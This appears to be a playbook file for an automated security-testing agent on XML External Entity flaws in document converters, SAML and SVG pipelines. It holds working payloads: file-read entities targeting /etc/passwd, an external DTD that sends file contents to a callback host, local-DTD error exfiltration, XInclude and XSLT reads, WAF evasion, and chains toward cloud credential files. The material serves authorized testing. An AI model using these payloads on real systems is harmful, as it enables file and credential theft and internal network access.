---
name: xxe
description: XXE in document converters, SAML/SOAP parsers, and SVG pipelines — file read, blind OOB, XInclude fallbacks
class: xxe
tier: conditional
display_name: XXE (XML External Entity, SSRF/File Read via XML)
cwe:
- 611
- 776
keywords:
- xxe
- xml external entity
- dtd
- xinclude
triggers:
- xml
- soap
- dtd
- svg upload
- docx
- xlsx
- rss
- xml parser
- saml
closure: XML parsers reject external entities and DOCTYPE (or resolve locally only) on every accepting endpoint, or the file-read or SSRF is proven
---
# XXE

## When this applies

- A **document conversion** runs server-side: docx/xlsx/pptx/odt → PDF, Office → HTML preview, spreadsheet import, LibreOffice headless, Apache POI, docx4j, Aspose.
- **SVG or image upload** feeds a renderer: avatar pipeline, thumbnailer, ImageMagick/librsvg/Inkscape, "convert to PNG" endpoints.
- **SAML ACS** or SOAP/XML-RPC endpoints — the parser runs on the assertion before signature verification.
- An endpoint that normally takes JSON but will accept `Content-Type: application/xml` (Spring's `Jaxb2RootElementHttpMessageConverter`, JAXB `Unmarshaller`, .NET `XmlSerializer`).
- **XSLT/report engines**: JasperReports, Apache FOP, `xml-stylesheet` processing instructions, anything that calls `document()`.
- Config importers, RSS/Atom fetchers, plist/Android manifest parsers, and PDF XFA forms.

## Mature-program reality

Default-config XXE is gone on the mainstream stacks: Java frameworks set `disallow-doctype-decl`, .NET 4.5.2+ sets `DtdProcessing.Prohibit` and `XmlResolver = null`, PHP 8 disables external entity loading, Go `encoding/xml` and the popular Node parsers have no entity support at all. Sending `<!DOCTYPE x [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` to a random JSON API is a wasted request in 2026.

What still works:

1. **Document converters.** The XML is inside a ZIP (OOXML/ODF) or an SVG, so the DOCTYPE never appears at the HTTP layer and never trips a WAF or a body scanner. POI, docx4j, LibreOffice, and Aspose have all shipped XXE-relevant defaults or CVEs in this window.
2. **SAML.** The assertion parser runs *before* signature validation. Some service providers parse with a permissive factory and then verify; the entity fires during parse.
3. **Content-type switching.** A JSON endpoint that also registers an XML message converter will parse your XML with a different, often older, factory than the one the XML-native endpoints use.
4. **XInclude and XSLT.** Where DOCTYPE is blocked, `XInclude` (needs `setXIncludeAware(true)`) and XSLT `document()` (needs a transform endpoint) remain separate, less-hardened code paths.
5. **Blind exfiltration without egress.** Local DTD repurposing and error-based exfiltration work on a network that blocks outbound traffic entirely — which is the normal case for a mature target.

Note the shift in impact: XXE → cloud metadata is largely dead. IMDSv2 requires a PUT plus a token header, GCP requires `Metadata-Flavor: Google`, Azure requires `Metadata: true`. An XML `SYSTEM` identifier sets no headers and issues a GET. The remaining SSRF value is internal services without auth (Redis, Elasticsearch, an unauthenticated k8s API, the Docker socket via a TCP proxy), not IAM credentials.

## Fingerprint first

| Probe | Answer | Implication |
|---|---|---|
| `<!DOCTYPE x [<!ENTITY e SYSTEM "http://<token>.oast">]><x>&e;</x>` | DNS/HTTP hit | External entities resolve and egress is open — full ladder available |
| same | 200, no hit, no error | Entities silently dropped. Try XInclude, then stop |
| same | 400/500 naming `DOCTYPE is disallowed` | Hardened parser. Stop on this endpoint |
| same | 500 naming `UnknownHostException` / `Connection refused` | Resolution attempted but egress blocked — go to local DTD or error-based |
| `Content-Type: application/xml` on a JSON route | 415 | No XML converter; wrong route |
| same | 200 or a different error | XML converter exists — a second parser to test |

Then one file-read probe against a known-present file: `file:///etc/hostname` (Linux) or `file:///c:/windows/win.ini` (Windows). `/etc/passwd` is heavily signatured; `hostname` and `win.ini` are not.

## Test ladder

**Rung 1 — OAST-only entity (1 request).** No file read, no error, just a callback. Cheapest possible confirmation and the quietest thing you can send. `configure_callback_endpoint`, embed the token host, `check_callback_hits`.

**Rung 2 — direct file read (1 request).**

```xml
<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/hostname">]><x>&e;</x>
```

Oracle: the hostname appears in the response body, transformed output, or an error. If the body is a PDF, grep the extracted text; if it is an image, the entity will not render — use OAST instead.

**Rung 3 — content-type switch (2 requests).** Replay the same endpoint with `Content-Type: application/xml`, `text/xml`, and `application/soap+xml`. Oracle: a 200 or a parser error that differs from the JSON error. This finds the second parser that nobody hardened.

**Rung 4 — wrapper selection.** Same entity, different scheme, in this order: `file://`, `http://`, `jar:file:///...!/`, `netdoc:///etc/passwd` (Java), `php://filter/convert.base64-encode/resource=/etc/passwd` (PHP, only if the app enabled entity loading), `expect://id` (PHP, module almost never present). Oracle: content or a scheme-specific error naming the wrapper.

**Rung 5 — blind exfil with egress.** External DTD on your listener:

```xml
<!DOCTYPE x [<!ENTITY % dtd SYSTEM "http://<token>.oast/x.dtd"> %dtd;]>
```

```dtd
<!ENTITY % f SYSTEM "file:///etc/hostname">
<!ENTITY % e "<!ENTITY &#x25; ex SYSTEM 'http://%f;.<token>.oast/'>">
%e; %ex;
```

The parameter-entity indirection is required: a general entity cannot be used inside a markup declaration in the internal subset, so the file content must be spliced through an external DTD.

**Rung 6 — local DTD repurposing (no egress).** The technique that still works behind a default-deny egress policy. Find a DTD already on disk that declares a parameter entity you can redefine, then point your DOCTYPE at it:

```xml
<!DOCTYPE x [
  <!ENTITY % local_dtd SYSTEM "file:///usr/share/xml/fontconfig/fonts.dtd">
  <!ENTITY % ISOamso '
    <!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
    <!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///nonexistent/&#x25;file;&#x27;>">
    &#x25;eval;
    &#x25;error;
  '>
  %local_dtd;
]>
```

The parse error quotes the path, and the path contains the file. Candidate DTDs: `/usr/share/xml/fontconfig/fonts.dtd`, `/usr/share/yelp/dtd/docbookx.dtd`, `/usr/share/xml/scrollkeeper/dtds/scrollkeeper-omf.dtd`, and any app-bundled `.dtd` you can name from a stack trace. This is error-based exfiltration with zero network egress — the highest-value blind technique in the class.

**Rung 7 — XInclude (when DOCTYPE is blocked).**

```xml
<root xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text" href="file:///etc/hostname"/>
</root>
```

No DOCTYPE, so a `disallow-doctype-decl` filter does not see it. Requires `setXIncludeAware(true)`, which is off by default but on in some document pipelines.

**Rung 8 — XSLT `document()`.** If a transform endpoint accepts a stylesheet:

```xml
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
  <xsl:template match="/"><xsl:copy-of select="document('file:///etc/hostname')"/></xsl:template>
</xsl:stylesheet>
```

Also works via `<?xml-stylesheet href="..."?>` when the server renders the PI.

**Rung 9 — OOXML/SVG repackaging.** Take a valid docx, unzip, insert the DOCTYPE and entity into `word/document.xml`, rezip, upload to the converter. For SVG, put the DOCTYPE at the top of the SVG and reference the entity in a `<text>` node. Oracle: the converted PDF/PNG contains the file content, or the OAST fires during conversion.

### Non-obvious techniques

- **Local DTD repurposing** (rung 6) is the only blind technique that survives a no-egress network. Learn one DTD path per base image and reuse it.
- **Content-type switching** finds a second parser on the same route — the JSON converter and the XML converter are configured independently, and only one gets hardened.
- **`jar:` and `netdoc:`** on Java bypass naive `file:` denylists; `netdoc:///etc/passwd` is a `URLConnection` handler that reads the file.
- **UTF-16BE body with a BOM** defeats WAFs that only scan UTF-8 for `<!DOCTYPE`, because the parser decodes by BOM while the WAF sees interleaved NULs.
- **SAML pre-signature parse.** Send the assertion with the entity and an invalid signature. A parse-time callback proves the parser is vulnerable even though the signature check fails afterwards — and that is still a valid finding.

### Stop rules

- `DOCTYPE is disallowed` or `DtdProcessing.Prohibit` in the error → parser hardened, and no wrapper will change that. Stop.
- OAST probe produces no hit, no error, and no latency change after 3 shapes → entity resolution is off. Do not try ten more encodings.
- `file://` returns empty for every path including `/etc/hostname` → the entity resolves but output is suppressed; switch to OAST or error-based, not more paths.
- XInclude returns `unrecognized element` → `setXIncludeAware` is off. Stop.

## Verification discipline

- **Baseline** is the same XML with a benign entity (`<!ENTITY e "hello">`) — proves the document parses and the field reaches the parser.
- **Control** for file read is a path that does not exist; it must error differently from the real path.
- OOB: the callback must correlate to the exact request (token in the hostname or path), not to unrelated scanner traffic.
- File read: quote the content, not the path. `root:x:0:0:` or `[extensions]` is proof; "the parser accepted DOCTYPE" is not.
- For blind: show the error message containing the file content, or the DNS label carrying it.
- Never claim SSRF from a `SYSTEM "http://127.0.0.1:PORT"` unless you can show a port-open vs port-closed differential or the service's response body.

## Evidence to file

- The exact XML body and the transport that carried it (raw body, multipart part, ZIP entry name, SVG file).
- Exchange IDs for baseline (benign entity) and probe.
- For OOB: the callback hit with timestamp and the correlation token.
- For file read: the extracted bytes, the path, and the response location (body, PDF text, error message).
- For converters: the original file, the modified entry, and the converted output containing the content.
- The parser and version if the error trace names it — the fix is per-library.

## Dead ends

- Plain `<!DOCTYPE ... SYSTEM "file:///etc/passwd">` against a JSON API — no XML parser is registered.
- `expect://` — the PHP expect module is not installed anywhere that matters.
- PHP `php://filter` in an entity on PHP 8 — external entity loading is off by default; `libxml_disable_entity_loader` is a deprecated no-op.
- XXE → AWS metadata — IMDSv2 needs a PUT and a token header; an entity cannot send either. Same for GCP and Azure, which need custom headers.
- Billion laughs as a bounty — DoS, out of scope, and it will get you banned.
- `jar:` against a target with no JDK on the classpath.
- Retrying the same DOCTYPE with different casing, CDATA, or comments after a `disallow-doctype-decl` error — the feature flag is off, not the signature.

## Chain opportunities

| Primitive | Chains into |
|---|---|
| `xxe_file_read` | `.env`, `web.config`, `~/.aws/credentials` → cloud keys → `ssrf` to metadata with the right headers |
| `xxe_ssrf_internal` | unauthenticated Redis/Elasticsearch/k8s API → data access or `rce` via a job |
| `xxe_in_docx_converter` | file read on a worker host that often sits in a different network segment than the web tier |
| `xxe_in_saml` | pre-signature parse → assertion forgery if the SP also has signature-wrapping bugs |
| `xxe_error_based` | partial file read of a config that names a second host → `ssrf` pivot |

Record `xxe_oob`, `xxe_file_read`, `xxe_blind_error`, and `xxe_doc_converter` separately. The converter primitive is the one worth recording even at "only read `/etc/hostname`" impact — it proves a parser with entities is reachable from an upload path, and that is the pivot to every config file on the worker.
